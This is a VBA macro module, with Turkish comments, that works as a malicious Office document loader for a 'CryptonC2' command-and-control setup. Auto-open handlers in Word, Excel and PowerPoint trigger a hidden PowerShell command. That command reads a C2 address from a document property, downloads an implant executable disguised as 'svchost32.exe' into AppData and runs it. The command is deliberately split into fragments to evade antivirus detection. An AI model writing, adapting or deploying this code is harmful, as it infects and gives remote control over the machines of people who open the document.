Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Komut tek metin olarak gecmez: rastgele parcalardan
'  birlestirilir (obfuskasyon fonksiyonu yok, AV dostu).
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject("WScript.Shell")
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
    s = "power" & "shell" & " -w hid" & "den -nop " & "-c """ & "$f=$en" & "v:ap" & "pdata+'\" & "svchost" & "32." & "exe';(Ne" & "w-Obje" & "ct Net.W" & "ebClien" & "t).Do" & "wnlo" & "adFile(" & "'%U%/i" & "mplant." & "exe'" & ",$f);" & "saps" & " $f '%U%'" & " -w h"""
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
